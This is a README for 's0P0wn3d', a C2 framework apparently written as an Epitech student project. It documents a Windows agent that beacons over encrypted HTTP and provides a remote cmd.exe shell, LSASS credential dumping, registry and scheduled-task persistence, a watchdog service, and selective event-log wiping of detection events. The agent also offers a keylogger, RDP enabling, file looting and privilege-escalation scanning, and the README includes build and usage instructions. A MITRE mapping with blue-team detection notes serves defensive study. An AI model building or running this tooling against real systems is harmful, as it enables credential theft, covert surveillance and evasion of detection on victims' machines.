# s0P0wn3d

C2 (Command & Control) tool written in C. Agent targets Windows, controller runs on any platform (Linux, macOS, Windows).

## Architecture

```
+----------------+         HTTP/8080          +----------------+
|   Controller   |<-------------------------->|     Agent      |
| (any platform) |   RSA-2048 + AES-256-CBC   |   (Windows)    |
+----------------+                            +----------------+
     CLI input                                   beacon loop
     session mgmt                                shell, creds,
     dump storage                                persist, loot,
     HTTP server (threaded)                      keylog, rdp...
```

**Protocol flow:**
1. Agent -> `GET /key` -> receives RSA-2048 public key (base64)
2. Agent -> `POST /handshake` -> sends AES-256 session key (RSA encrypted)
3. Agent -> `GET /ping` -> receives encrypted command (AES-256-CBC)
4. Agent -> `POST /result` -> sends encrypted output
5. Agent -> `POST /dump` -> sends encrypted LSASS memory dump

## Milestones

| Milestone | Description | MITRE ATT&CK |
|-----------|-------------|---------------|
| M0 | HTTP heartbeat, cJSON, basic beacon | T1071.001 |
| M1 | Persistent cmd.exe shell, session management | T1059.003 |
| M2 | RSA-2048 OAEP key exchange + AES-256-CBC encryption | T1573 |
| M3 | LSASS memory dump (credential extraction) | T1003.001 |
| M4 | Registry Run key, Scheduled Task, Watchdog service, Event log cleaning | T1547.001, T1053.005, T1543.003, T1070.004 |
| M5 | RDP control, file discovery, keylogger, privesc scanner | T1021.001, T1083, T1005, T1056.001, T1574.009, T1548.002 |

## Project Structure

```
s0p0wn3d/
|-- agent/
|   |-- main.c          Entry point, beacon loop, command dispatcher
|   |-- shell.c/.h      Persistent cmd.exe /k session (pipes + PeekNamedPipe)
|   |-- memdump.c/.h    LSASS process memory dump (ReadProcessMemory)
|   |-- persist.c/.h    Registry Run key + Scheduled Task
|   |-- stealth.c/.h    Event log cleaning (PowerShell)
|   |-- rdp.c/.h        RDP enable/disable (registry + firewall)
|   |-- loot.c/.h       Recursive file discovery
|   |-- keylog.c/.h     Low-level keyboard hook (SetWindowsHookEx)
|   |-- privesc.c/.h    Privilege escalation scanner (token, services, UAC)
|   |-- watchdog.c      Watchdog service (restarts agent if killed)
|-- controller/
|   |-- main.c          HTTP server (threaded), CLI, crypto, dump reception
|   |-- session.c/.h    Session table management
|-- shared/
|   |-- protocol.h      Constants, endpoints, command definitions
|   |-- http.c/.h       Minimal HTTP client/server
|   |-- crypto.c/.h     RSA-2048 OAEP + AES-256-CBC (OpenSSL 3)
|   |-- cJSON.c/.h      JSON parser (cJSON v1.7.17)
|-- build.sh            Build script for Windows (MSYS2 MINGW64)
|-- Makefile            Build system (cross-compile from Linux/macOS)
```

## Prerequisites

### Controller (Linux / macOS / Windows)

```bash
# macOS
brew install openssl@3

# Debian/Ubuntu/Kali
sudo apt install libssl-dev

# Windows (MSYS2 MINGW64)
pacman -S mingw-w64-x86_64-gcc mingw-w64-x86_64-openssl
```

### Agent (Windows)

**Option A -- Build on Windows with MSYS2 (recommended):**

```bash
# Install MSYS2 from https://www.msys2.org
# Open "MSYS2 MINGW64" terminal, then:
pacman -S mingw-w64-x86_64-gcc mingw-w64-x86_64-openssl
```

**Option B -- Cross-compile from Linux:**

```bash
sudo apt install gcc-mingw-w64-x86-64 libssl-dev
```

## Build

### Quick build (Windows/MSYS2)

```bash
git clone https://github.com/SmilyTheOne/s0p0wn3d.git
cd s0p0wn3d && git checkout dev
bash build.sh all    # builds controller + agent + watchdog
```

### Makefile (Linux/macOS cross-compile)

```bash
make controller    # Build controller (native)
make agent         # Build agent (MinGW cross-compile)
make all           # Build both
make clean         # Remove artifacts
```

### Manual build

**Controller (Linux):**

```bash
gcc -Wall -Wextra -std=c11 -I. -O2 \
    -o controller/s0p0wn3d_controller \
    controller/main.c controller/session.c \
    shared/http.c shared/crypto.c shared/cJSON.c \
    -lpthread -lssl -lcrypto
```

**Controller (macOS with Homebrew):**

```bash
gcc -Wall -Wextra -std=c11 -I. \
    -I/opt/homebrew/opt/openssl@3/include \
    -O2 -o controller/s0p0wn3d_controller \
    controller/main.c controller/session.c \
    shared/http.c shared/crypto.c shared/cJSON.c \
    -lpthread -L/opt/homebrew/opt/openssl@3/lib -lssl -lcrypto
```

**Agent (Windows/MSYS2 MINGW64):**

```bash
gcc -Wall -Wextra -std=c11 -I. -O2 \
    -o agent/s0p0wn3d_agent.exe \
    agent/main.c agent/shell.c agent/memdump.c \
    agent/persist.c agent/stealth.c agent/rdp.c \
    agent/loot.c agent/keylog.c \
    shared/http.c shared/crypto.c shared/cJSON.c \
    -lws2_32 -lwinmm -lole32 -ladvapi32 -lssl -lcrypto
```

## Usage

### 1. Start the controller

```bash
./controller/s0p0wn3d_controller      # Linux/macOS
./controller/s0p0wn3d_controller.exe   # Windows/MSYS2
```

```
+==========================================================+
|   s0P0wn3d C2 Controller -- M5 (Extended)                |
+==========================================================+
[controller] listening on 0.0.0.0:8080
[controller] crypto: RSA-2048-OAEP + AES-256-CBC
[controller] type 'help' for commands

s0p0wn3d>
```

The HTTP server runs in a background thread -- the CLI is always responsive.

### 2. Start the agent

In a separate terminal (or on another machine):

```bash
./agent/s0p0wn3d_agent.exe
```

The agent will:
- Connect to the controller at `C2_HOST:C2_PORT` (default `127.0.0.1:8080`)
- Perform the RSA/AES handshake automatically
- Start the beacon loop (polls every 5 seconds)

You should see in the controller:
```
[controller] 127.0.0.1 -> GET /key
[session] new agent registered: pending
[controller] 127.0.0.1 -> POST /handshake (key idx=0)
```

### 3. Controller commands

#### Shell

| Command | Description |
|---------|-------------|
| `<any text>` | Execute as a shell command (cmd.exe) |
| `shell_stop` | Stop the persistent shell session |

```
s0p0wn3d> whoami
[controller] queued: shell "whoami" (seq 1)
  +-- output ----------------------------------------
  | desktop-abc\admin
  +-------------------------------------------------
```

#### Reconnaissance

| Command | Description |
|---------|-------------|
| `info` | Get system info (user, OS, PID, persistence status) |
| `loot` | Scan `C:\Users` for interesting files |
| `loot C:\Projects` | Scan a specific directory |

```
s0p0wn3d> info
  +-- output ----------------------------------------
  | user: admin
  | os: Windows 10.0 (build 19045)
  | pid: 4832
  | persist: runkey+task
  +-------------------------------------------------
```

#### Credential Access

| Command | Description |
|---------|-------------|
| `creds` | Dump LSASS process memory (requires admin/SYSTEM) |

Dumps are saved in the `dumps/` directory on the controller.

#### Persistence

| Command | Description |
|---------|-------------|
| `persist` | Enable persistence (Registry Run key + Scheduled Task) |
| `unpersist` | Remove all persistence mechanisms |
| `watchdog` | Install the watchdog service (auto-restart) |
| `watchdog_stop` | Uninstall the watchdog service |

#### Stealth

| Command | Description |
|---------|-------------|
| `clean_logs` | Remove detection artifacts from Windows Event Logs |

Targeted Event IDs:
- Security 4688 (Process Creation)
- Security 4697 (Service Installed)
- System 7045 (Service Installed)
- Application 1000 (Application Error)

#### Lateral Movement

| Command | Description |
|---------|-------------|
| `rdp_on` | Enable Remote Desktop (registry + firewall rule) |
| `rdp_off` | Disable Remote Desktop |

#### Privilege Escalation

| Command | Description |
|---------|-------------|
| `privesc` | Scan for local privilege escalation vectors |

Checks: token privileges (SeDebug, SeImpersonate...), unquoted service paths, AlwaysInstallElevated, UAC configuration, writable PATH directories.

#### Keylogger

| Command | Description |
|---------|-------------|
| `keylog_start` | Start the keyboard hook |
| `keylog_stop` | Stop the keyboard hook |
| `keylog_read` | Retrieve captured keystrokes |

```
s0p0wn3d> keylog_start
  | keylog: started

s0p0wn3d> keylog_read
  | admin[TAB]P@ssw0rd123[ENTER]

s0p0wn3d> keylog_stop
  | keylog: stopped
```

#### Session Management

| Command | Description |
|---------|-------------|
| `sessions` | List all connected agents |
| `status` | Show RSA key and session key status |
| `help` | Show available commands |
| `quit` | Exit the controller |

## Configuration

Edit `shared/protocol.h` before building:

```c
#define C2_HOST       "127.0.0.1"   // Controller IP (agent connects here)
#define C2_PORT       8080          // Controller port
#define POLL_INTERVAL 5             // Beacon interval (seconds)
```

For remote deployment, set `C2_HOST` to the controller machine's IP.

## MITRE ATT&CK Mapping

| Technique | ID | Implementation | Blue Team Note |
|-----------|----|----------------|----------------|
| Application Layer Protocol: Web | T1071.001 | HTTP beacon (GET/POST) | Monitor for periodic HTTP traffic to non-standard ports (Sysmon Event ID 3). Inspect User-Agent strings and POST body entropy for anomalies. |
| Command and Scripting Interpreter: Windows Command Shell | T1059.003 | Persistent cmd.exe /k | Alert on cmd.exe spawned as a child of an unsigned or unusual parent process (Sysmon Event ID 1, field ParentImage). |
| Encrypted Channel | T1573 | RSA-2048 OAEP + AES-256-CBC | High-entropy HTTP bodies on a non-TLS port are suspicious. Use Zeek/Suricata to flag base64-heavy POST traffic on port 8080. |
| OS Credential Dumping: LSASS Memory | T1003.001 | ReadProcessMemory on lsass.exe | Enable Credential Guard. Alert on processes opening lsass.exe with PROCESS_VM_READ (Sysmon Event ID 10, TargetImage: lsass.exe). |
| Boot/Logon Autostart: Registry Run Keys | T1547.001 | HKCU Run key | Monitor HKCU\...\Run for new values (Sysmon Event ID 13). Audit with Autoruns. |
| Scheduled Task | T1053.005 | schtasks /Create /SC ONLOGON | Alert on schtasks.exe /Create invocations (Security Event ID 4698). Review tasks with ONLOGON triggers. |
| Create or Modify System Process: Windows Service | T1543.003 | Watchdog service | Monitor for new service installations (System Event ID 7045). Flag services running from non-standard paths. |
| Indicator Removal: Clear Windows Event Logs | T1070.004 | Selective event removal | Alert on Security Event ID 1102 (audit log cleared). Use a SIEM to forward logs in real time so local deletion does not erase the central copy. |
| Remote Services: Remote Desktop Protocol | T1021.001 | Registry + firewall | Monitor changes to fDenyTSConnections registry value (Sysmon Event ID 13) and new firewall rules (netsh advfirewall). |
| File and Directory Discovery | T1083 | Recursive file scan | High-volume FindFirstFile/FindNextFile calls are unusual. EDR can flag rapid directory traversal from a single process. |
| Data from Local System | T1005 | Interesting file listing | Monitor for access to sensitive file paths (.ssh/*, *.kdbx, browser profile directories) by non-standard processes. |
| Input Capture: Keylogging | T1056.001 | SetWindowsHookEx WH_KEYBOARD_LL | Detect SetWindowsHookEx calls with WH_KEYBOARD_LL from unsigned binaries (ETW provider Microsoft-Windows-Win32k). |
| Hijack Execution Flow: Unquoted Service Path | T1574.009 | Service path enumeration | Audit services with `sc qc` for unquoted paths containing spaces. Fix by quoting ImagePath in the registry. |
| Abuse Elevation Control: AlwaysInstallElevated | T1548.002 | Registry check HKCU+HKLM | Monitor for AlwaysInstallElevated=1 via GPO audit. Disable both HKCU and HKLM keys. |

## Disclaimer

This project is developed for educational purposes as part of an Epitech curriculum. It is intended for use in controlled lab environments only. Unauthorized use against systems you do not own or have explicit permission to test is illegal.
